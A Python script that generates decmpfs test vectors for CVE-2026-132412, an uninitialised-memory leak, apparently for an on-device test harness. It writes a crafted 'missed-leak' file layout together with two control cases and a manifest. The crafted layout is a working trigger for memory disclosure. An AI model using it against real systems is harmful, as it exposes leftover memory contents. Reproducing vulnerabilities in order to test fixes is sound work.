#!/usr/bin/env python3
"""Build the CVE-2026-132412 "missed a spot" vector for the on-device
DecmpfsSweep harness (Documents/decmpfs_vectors/<name>/).

Published vector (willenborg.dev/blog/missed-a-spot):
  chunk 0 = 0xCC + 0xAA * 16        -> decodes to 16 bytes
  chunk 1 = 0xCC + 0xBB * 65536     -> decodes to 64 KiB
  uncompressed_size = 131072

decmpfs zeroes only [did_read, rounded_uplSize) = [65552, 131072), so
[16, 65536) is handed back uninitialised.

Usage: python3 make_vector.py [outdir]
"""
import os
import struct
import sys

CHUNK = 65536


def header(ctype, usize, reserved=0):
    # magic 0x636d7066 -> file bytes "fpmc"; type u8; usize u32 LE; 4 reserved
    return b"fpmc" + bytes([ctype, 0, 0, 0]) + struct.pack("<I", usize) + struct.pack("<I", reserved)


def rsrc(chunks):
    table_size = (len(chunks) + 1) * 4
    offsets = [table_size]
    body = b""
    cur = table_size
    for c in chunks:
        framed = b"\xCC" + c
        body += framed
        cur += len(framed)
        offsets.append(cur)
    return b"".join(struct.pack("<I", o) for o in offsets) + body


def emit(outdir, name, note, baseline_valid, decmpfs, rfork, original):
    d = os.path.join(outdir, name)
    os.makedirs(d, exist_ok=True)
    with open(os.path.join(d, "decmpfs.hex"), "w") as f:
        f.write(decmpfs.hex())
    with open(os.path.join(d, "rfork.bin"), "wb") as f:
        f.write(rfork)
    with open(os.path.join(d, "original.bin"), "wb") as f:
        f.write(original)
    return {"name": name, "note": note, "baseline_valid": baseline_valid}


def main():
    outdir = sys.argv[1] if len(sys.argv) > 1 else ".",
    outdir = outdir[0] if isinstance(outdir, tuple) else outdir
    configs = []

    # published vector
    aa16 = b"\xAA" * 16
    bb = b"\xBB" * CHUNK
    configs.append(emit(
        outdir, "missed-leak",
        "CVE-2026-132412: chunk0 decodes to 16 B, chunk1 to 64 KiB; hole [16,65536)",
        False,
        header(10, 2 * CHUNK), rsrc([aa16, bb]),
        aa16 + b"\xAA" * (CHUNK - 16) + bb))

    # control: both chunks full -> did_read == rounded_uplSize, no hole
    configs.append(emit(
        outdir, "missed-full",
        "control: both chunks full 64 KiB; nothing may be uninitialised",
        True,
        header(10, 2 * CHUNK), rsrc([b"\xAA" * CHUNK, b"\xBB" * CHUNK]),
        b"\xAA" * CHUNK + b"\xBB" * CHUNK))

    # control: one short chunk -> did_read = 16, memset covers the rest
    configs.append(emit(
        outdir, "missed-single",
        "control: single 16-B chunk; memset must zero [16,65536)",
        True,
        header(10, CHUNK), rsrc([aa16]), aa16 + b"\x00" * (CHUNK - 16)))

    import json
    with open(os.path.join(outdir, "manifest_missed.json"), "w") as f:
        json.dump({"configs": configs}, f, indent=1)
    print(json.dumps({"configs": configs}, indent=1))


if __name__ == "__main__":
    main()
